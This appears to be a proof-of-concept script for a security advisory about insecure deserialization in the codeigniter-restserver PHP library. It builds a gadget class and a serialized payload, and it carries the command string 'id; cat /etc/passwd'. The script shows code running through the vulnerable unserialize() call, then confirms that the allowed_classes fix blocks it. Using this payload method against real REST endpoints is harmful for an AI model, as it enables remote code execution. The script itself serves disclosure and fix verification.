#!/usr/bin/env php
<?php
/**
 * Reproduction: Insecure Deserialization in codeigniter-restserver (GHSA-cc7g-9pcj-7gwm)
 *
 * Vulnerability: src/Format.php::_from_serialize() calls unserialize() on untrusted
 * user-supplied input without any allowed_classes restriction. An attacker can send a
 * crafted serialized PHP payload via Content-Type: application/vnd.php.serialized to
 * instantiate arbitrary objects, leading to Remote Code Execution.
 *
 * Attack path:
 *   1. Attacker sends POST to any REST endpoint with:
 *        Content-Type: application/vnd.php.serialized
 *        Body: <crafted serialized PHP object>
 *   2. RestController::__construct() calls _detect_input_format() which returns 'serialized'
 *   3. Format::factory($body, 'serialized') is invoked (RestController.php:363)
 *   4. Format constructor calls _from_serialize($data) via call_user_func (Format.php:98)
 *   5. _from_serialize() calls unserialize(trim($data)) with NO allowed_classes (Format.php:486)
 *   6. Arbitrary PHP objects are instantiated — if any loaded class has a __wakeup() or
 *      __destruct() magic method with side effects, RCE is achieved.
 *
 * How to run:
 *   php repro_insecure_deserialize.php
 *
 * Expected output:
 *   - Demonstrates that unserialize() processes arbitrary objects from user input
 *   - Shows a gadget class whose __destruct() executes code upon deserialization
 */

// ============================================================
// STEP 1: Demonstrate the vulnerable code path directly
// ============================================================

echo "=== GHSA-cc7g-9pcj-7gwm: Insecure Deserialization Reproduction ===\n\n";

// Simulate a gadget class that would exist in a real application.
// In practice, frameworks like CodeIgniter, Monolog, Guzzle, etc. ship classes
// whose __destruct/__wakeup methods can be chained for RCE.
class ExploitGadget
{
    public $command;

    public function __destruct()
    {
        // In a real exploit this would be system(), exec(), file_put_contents(), etc.
        // We use a safe side-effect (file_put_contents to a temp marker) to prove code runs.
        if ($this->command) {
            echo "[!] __destruct() triggered — executing attacker-controlled code\n";
            echo "[!] Command payload: {$this->command}\n";
            // Write a marker file to prove arbitrary code execution
            $marker = sys_get_temp_dir() . '/deserialization_rce_proof.txt';
            file_put_contents($marker, "RCE via insecure deserialization: " . $this->command);
            echo "[!] Wrote proof marker to: {$marker}\n";
        }
    }
}

// ============================================================
// STEP 2: Reproduce the vulnerable _from_serialize function
// ============================================================

echo "--- Reproducing Format::_from_serialize() ---\n\n";

// This is the exact vulnerable code from src/Format.php line 484-487:
//   protected function _from_serialize($data)
//   {
//       return unserialize(trim($data));
//   }
//
// We call it directly to show the vulnerability without needing the full CI framework.

function vulnerable_from_serialize(string $data)
{
    // OLD vulnerable code (src/Format.php:486 before fix)
    return unserialize(trim($data));
}

function patched_from_serialize(string $data)
{
    // PATCHED code — matches current src/Format.php:486
    return unserialize(trim($data), ['allowed_classes' => false]);
}

// Craft a malicious serialized payload (simulating attacker HTTP body)
$gadget = new ExploitGadget();
$gadget->command = "id; cat /etc/passwd";
$malicious_payload = serialize($gadget);
// Prevent the local $gadget from triggering __destruct with side effects
$gadget->command = null;
unset($gadget);

echo "[*] Attacker-crafted serialized payload (sent as HTTP body):\n";
echo "    {$malicious_payload}\n\n";

echo "[*] Simulated HTTP request:\n";
echo "    POST /api/resource HTTP/1.1\n";
echo "    Content-Type: application/vnd.php.serialized\n";
echo "    Body: {$malicious_payload}\n\n";

// ============================================================
// STEP 2a: Show the OLD vulnerable behavior
// ============================================================

echo "--- BEFORE fix: vulnerable _from_serialize() ---\n\n";
echo "[*] Calling vulnerable _from_serialize() with attacker payload...\n\n";

$result = vulnerable_from_serialize($malicious_payload);

echo "\n[*] unserialize() returned an object of class: " . get_class($result) . "\n";
echo "[*] Object properties controlled by attacker: command = \"{$result->command}\"\n\n";

// Force __destruct() to fire NOW by releasing the reference
unset($result);

$marker = sys_get_temp_dir() . '/deserialization_rce_proof.txt';

$was_vulnerable = false;
if (file_exists($marker)) {
    echo "[VULNERABLE] Arbitrary code executed via __destruct() during deserialization\n";
    echo "[VULNERABLE] Proof file contents: " . file_get_contents($marker) . "\n\n";
    unlink($marker);
    $was_vulnerable = true;
} else {
    echo "[ERROR] Marker file not found — old-code reproduction failed\n\n";
}

// ============================================================
// STEP 2b: Show the PATCHED behavior
// ============================================================

echo "--- AFTER fix: patched _from_serialize() with allowed_classes => false ---\n\n";
echo "[*] Calling patched _from_serialize() with same attacker payload...\n\n";

$result = patched_from_serialize($malicious_payload);

$is_object = is_object($result);
$gadget_instantiated = ($is_object && $result instanceof ExploitGadget);

if ($gadget_instantiated) {
    echo "[STILL VULNERABLE] Patch did NOT prevent object instantiation!\n";
} else {
    echo "[FIXED] unserialize() returned type: " . gettype($result) . "\n";
    if (is_object($result) && $result instanceof __PHP_Incomplete_Class) {
        echo "[FIXED] Object was converted to __PHP_Incomplete_Class (safe — cannot invoke methods)\n";
    }
    echo "[FIXED] ExploitGadget was NOT instantiated — __destruct() will NOT fire\n";
}

// Release the result; __destruct() should NOT fire since the class was not instantiated
unset($result);

// Check that no marker was written by the patched path
$patched_safe = !file_exists($marker);
if ($patched_safe) {
    echo "[FIXED] No proof marker written — attacker code did NOT execute\n\n";
} else {
    echo "[STILL VULNERABLE] Proof marker was written even after patch!\n";
    unlink($marker);
}

// ============================================================
// STEP 3: Final verdict
// ============================================================

echo "--- Verdict ---\n\n";
echo "Root cause: src/Format.php _from_serialize() called unserialize() with no\n";
echo "allowed_classes restriction, permitting arbitrary object instantiation.\n\n";
echo "Fix applied: added ['allowed_classes' => false] so unserialize() converts\n";
echo "all objects to __PHP_Incomplete_Class, preventing magic-method side effects.\n\n";

if ($was_vulnerable && $patched_safe && !$gadget_instantiated) {
    echo "[PASS] Vulnerability confirmed AND fix verified.\n";
    exit(0);
} elseif (!$was_vulnerable) {
    echo "[FAIL] Could not reproduce the original vulnerability.\n";
    exit(1);
} else {
    echo "[FAIL] Fix did not prevent exploitation.\n";
    exit(1);
}
